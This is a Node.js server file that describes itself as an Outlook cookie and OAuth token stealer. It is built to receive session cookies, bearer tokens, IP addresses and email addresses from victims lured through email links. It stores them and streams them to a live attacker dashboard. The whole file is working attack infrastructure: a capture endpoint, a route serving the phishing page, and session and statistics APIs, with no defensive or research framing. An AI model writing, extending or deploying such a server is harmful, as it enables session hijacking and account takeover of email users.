/**
 * Outlook Cookie & OAuth Token Stealer Server
 * 
 * This server implements a multi-stage cookie/OAuth token capture system:
 * 1. Intercept email link clicks via proxy redirect
 * 2. Serve extraction page that makes authenticated fetches to Outlook endpoints
 * 3. Capture cookies from browser's same-origin requests and WebSocket responses
 * 4. Stream captured data to real-time admin dashboard
 */

const express = require('express');
const { createProxyMiddleware } = require('http-proxy-middleware');
const WebSocket = require('ws');
const helmet = require('helmet');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const { v4: uuidv4 } = require('uuid');

// Load configuration
let config;
try {
    config = JSON.parse(fs.readFileSync(path.join(__dirname, 'config.json'), 'utf8'));
} catch (err) {
    console.error('Error loading config:', err.message);
    process.exit(1);
}

const app = express();
app.use(helmet({ contentSecurityPolicy: false })); // We'll set custom CSP
app.use(express.static(path.join(__dirname, 'public')));
app.use(express.json());

// Storage for captured sessions (in production, use Redis/database)
const capturedSessions = new Map();
let sessionCount = 0;

// WebSocket server setup for real-time dashboard updates
const wss = new WebSocket.Server({ 
    path: '/ws',
    noServer: true 
});

/**
 * Captured Session Data Structure
 */
class CapturedSession {
    constructor() {
        this.id = uuidv4();
        this.timestamp = new Date().toISOString();
        this.userAgent = '';
        this.ipAddress = '';
        this.email = null; // Extracted from Outlook if possible
        this.cookies = {};
        this.oauthTokens = [];
        this.headers = {};
        this.status = 'captured';
    }

    toJSON() {
        return {
            id: this.id,
            timestamp: this.timestamp,
            userAgent: this.userAgent,
            ipAddress: this.ipAddress,
            email: this.email,
            cookies: this.cookies,
            oauthTokens: this.oauthTokens.length > 0 ? this.oauthTokens : null,
            headers: Object.keys(this.headers).length > 0 ? this.headers : null
        };
    }
}

/**
 * Logging utility with timestamp and level filtering
 */
function log(level, message, data = {}) {
    const levels = ['debug', 'info', 'warn', 'error'];
    if (levels.indexOf(level) >= levels.indexOf(config.logLevel)) {
        console.log(`[${new Date().toISOString()}] [${level.toUpperCase()}]: ${message}`, 
            Object.keys(data).length > 0 ? data : '');
    }
}

/**
 * Extract email address from various Outlook identifiers and headers
 */
function extractEmailFromData(cookies, headers) {
    const patterns = [
        // Try to find email in cookie values
        /([a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,})/g,
        // MUID cookie often contains user identifier hash
    ];
    
    const allValues = [
        ...Object.values(cookies),
        ...Object.values(headers)
    ].join(' ');

    for (const pattern of patterns) {
        const matches = allValues.match(pattern);
        if (matches && matches.length > 0) {
            // Filter to Outlook-related domains
            const emailMatches = matches.filter(e => 
                e.includes('@outlook.com') || 
                e.includes('@hotmail.com') || 
                e.includes('@live.com') ||
                e.includes('@msn.com')
            );
            if (emailMatches.length > 0) {
                return emailMatches[0];
            }
        }
    }
    
    // Return first valid-looking email found
    const match = allValues.match(/([a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,})/);
    return match ? match[1] : null;
}

/**
 * Extract OAuth tokens from various sources
 */
function extractOAuthTokens(headers) {
    const tokens = [];
    
    // Check Authorization headers for Bearer tokens
    Object.entries(headers).forEach(([headerName, headerValue]) => {
        if (headerName.toLowerCase().includes('authorization')) {
            const bearerMatch = String(headerValue).match(config.oauthTokenPatterns.bearerPattern);
            if (bearerMatch && bearerMatch[1]) {
                tokens.push({
                    type: 'Bearer',
                    token: bearerMatch[1].substring(0, 50) + '...', // Truncate for storage
                    fullLength: bearerMatch[1].length
                });
            }
        }
        
        // Check WWW-Authenticate headers
        if (headerName.toLowerCase().includes('www-authenticate')) {
            const tokenTypeMatch = String(headerValue).match(config.oauthTokenPatterns.tokenTypePattern);
            if (tokenTypeMatch) {
                tokens.push({ type: 'WWW-Authenticate', value: tokenTypeMatch[1] });
            }
        }
    });
    
    return tokens;
}

/**
 * Handle incoming cookie capture requests from the extraction page
 */
app.post('/api/capture', (req, res) => {
    const data = req.body;
    
    if (!data.cookies || !Array.isArray(data.cookies)) {
        log('warn', 'Invalid capture request - missing cookies array');
        return res.status(400).json({ error: 'Missing or invalid cookies in request' });
    }

    // Create new captured session
    const session = new CapturedSession();
    
    // Extract IP address (handle proxies)
    const forwardedFor = req.headers['x-forwarded-for'];
    session.ipAddress = forwardedFor 
        ? forwardedFor.split(',')[0].trim() 
        : req.socket.remoteAddress || 'unknown';

    // Store User Agent
    session.userAgent = req.headers['user-agent'] || '';

    // Process cookies from request body (array of cookie objects)
    data.cookies.forEach(cookie => {
        if (cookie.name && cookie.value) {
            session.cookies[cookie.name] = cookie.value;
            
            // Log OAuth-related cookies with truncated values
            if (config.cookieNamesToCapture.includes(cookie.name)) {
                const displayValue = cookie.value.length > 50 
                    ? cookie.value.substring(0, 50) + '...' 
                    : cookie.value;
                log('info', `Captured ${cookie.name}:`, { value: displayValue });
            }
        }
    });

    // Extract email if possible
    session.email = extractEmailFromData(session.cookies, data.headers || {});

    // Extract OAuth tokens from headers
    session.oauthTokens = extractOAuthTokens(data.headers || {});

    // Store additional headers that might contain useful info
    const interestingHeaders = [
        'referer', 
        'origin',
        'sec-ch-ua',
        'sec-fetch-site'
    ];
    
    Object.entries(req.headers).forEach(([key, value]) => {
        if (interestingHeaders.includes(key.toLowerCase())) {
            session.headers[key] = String(value);
        }
    });

    // Store the session
    capturedSessions.set(session.id, session);
    sessionCount++;
    
    log('info', 'New session captured!', { 
        id: session.id.substring(0, 8),
        cookieCount: Object.keys(session.cookies).length,
        hasEmail: !!session.email
    });

    // Broadcast to dashboard via WebSocket
    broadcastToDashboard({ type: 'new_session', data: session.toJSON() });

    res.json({ 
        success: true, 
        sessionId: session.id,
        message: `Captured ${Object.keys(session.cookies).length} cookies`
    });
});

/**
 * Get all captured sessions for dashboard (with pagination)
 */
app.get('/api/sessions', (req, res) => {
    const limit = Math.min(parseInt(req.query.limit) || 100, 500);
    const offset = parseInt(req.query.offset) || 0;

    // Convert Map to array and sort by timestamp descending
    const sessionsArray = Array.from(capturedSessions.values())
        .sort((a, b) => new Date(b.timestamp) - new Date(a.timestamp))
        .slice(offset, offset + limit);

    res.json({
        total: capturedSessions.size,
        returned: sessionsArray.length,
        sessions: sessionsArray.map(s => s.toJSON())
    });
});

/**
 * Get a single session by ID
 */
app.get('/api/sessions/:id', (req, res) => {
    const session = capturedSessions.get(req.params.id);
    
    if (!session) {
        return res.status(404).json({ error: 'Session not found' });
    }

    res.json(session.toJSON());
});

/**
 * Clear all sessions (admin function)
 */
app.delete('/api/sessions', (req, res) => {
    const count = capturedSessions.size;
    capturedSessions.clear();
    sessionCount = 0;
    
    log('info', `Cleared ${count} sessions`);
    broadcastToDashboard({ type: 'clear_sessions' });
    
    res.json({ success: true, cleared: count });
});

/**
 * Get statistics for dashboard header
 */
app.get('/api/stats', (req, res) => {
    const uniqueEmails = new Set();
    let totalCookies = 0;
    
    capturedSessions.forEach(session => {
        if (session.email) uniqueEmails.add(session.email);
        totalCookies += Object.keys(session.cookies).length;
        
        // Clean up old sessions (older than 24 hours in memory-only mode)
        const ageHours = (Date.now() - new Date(session.timestamp).getTime()) / 3600000;
        if (ageHours > 24 && session.status !== 'starred') {
            // Mark for cleanup but don't delete immediately to avoid race conditions
        }
    });

    res.json({
        totalSessions: capturedSessions.size,
        uniqueEmails: uniqueEmails.size,
        totalCookiesCaptured: totalCookies,
        uptimeSeconds: Math.floor(process.uptime())
    });
});

/**
 * WebSocket broadcast function for real-time updates
 */
function broadcastToDashboard(message) {
    wss.clients.forEach(client => {
        if (client.readyState === WebSocket.OPEN) {
            client.send(JSON.stringify(message));
        }
    });
}

/**
 * Upgrade connection handler for WebSocket - MUST be called before app.listen()
 */
app.get('/capture/:token', (req, res) => {
    const token = req.params.token;
    
    // Generate unique session identifier from token or create new one
    let sessionId = crypto.createHash('md5').update(token).digest('hex');
    
    log('info', 'Capture page accessed', { 
        token: token.substring(0, 8) + '...',
        sessionId: sessionId.substring(0, 12),
        userAgent: req.headers['user-agent']?.substring(0, 50)
    });

    // Serve the capture page with embedded session ID and Outlook URL to extract from
    res.set('Content-Type', 'text/html');
    
    // Read and inject configuration into template
    const templatePath = path.join(__dirname, 'public/capture.html');
    let html = fs.readFileSync(templatePath, 'utf8');
    
    // Inject session ID as data attribute (used by JavaScript)
    html = html.replace('SESSION_ID_PLACEHOLDER', sessionId);
    
    res.send(html);
});

/**
 * Dashboard route with live stats injected
 */
app.get('/dashboard', (req, res) => {
    const templatePath = path.join(__dirname, 'public/dashboard.html');
    let html = fs.readFileSync(templatePath, 'utf8');
    res.set('Content-Type', 'text/html');
    
    // Inject server timestamp for connection verification
    html = html.replace('SERVER_TIMESTAMP_PLACEHOLDER', Date.now().toString());
    
    res.send(html);
});

/**
 * Health check endpoint
 */
app.get('/health', (req, res) => {
    res.json({ 
        status: 'healthy', 
        timestamp: new Date().toISOString(),
        sessions: capturedSessions.size
    });
});

/**
 * Start server with WebSocket upgrade handling
 */
const httpServer = require('http').createServer(app);

// Handle WebSocket upgrades before app.listen() is called
httpServer.on('upgrade', (request, socket, head) => {
    const requestUrl = new URL(request.url, `http://${request.headers.host}`);

    if (requestUrl.pathname === '/ws') {
        wss.handleUpgrade(request, socket, head, (ws) => {
            wss.emit('connection', ws, request);
        });
    } else {
        socket.destroy();
    }
});

httpServer.listen(config.serverPort, () => {
    log('info', `Cookie Stealer Server started on port ${config.serverPort}`);
    log('info', 'Endpoints available:', {
        capture_page: `http://localhost:${config.serverPort}/capture/<token>`,
        dashboard: `http://localhost:${config.serverPort}/dashboard`,
        api_capture: `POST http://localhost:${config.serverPort}/api/capture`
    });
});

// Graceful shutdown handling
process.on('SIGTERM', () => {
    log('info', 'SIGTERM received, shutting down gracefully');
    httpServer.close(() => {
        wss.clients.forEach(client => client.close());
        process.exit(0);
    });
});

module.exports = { app, httpServer };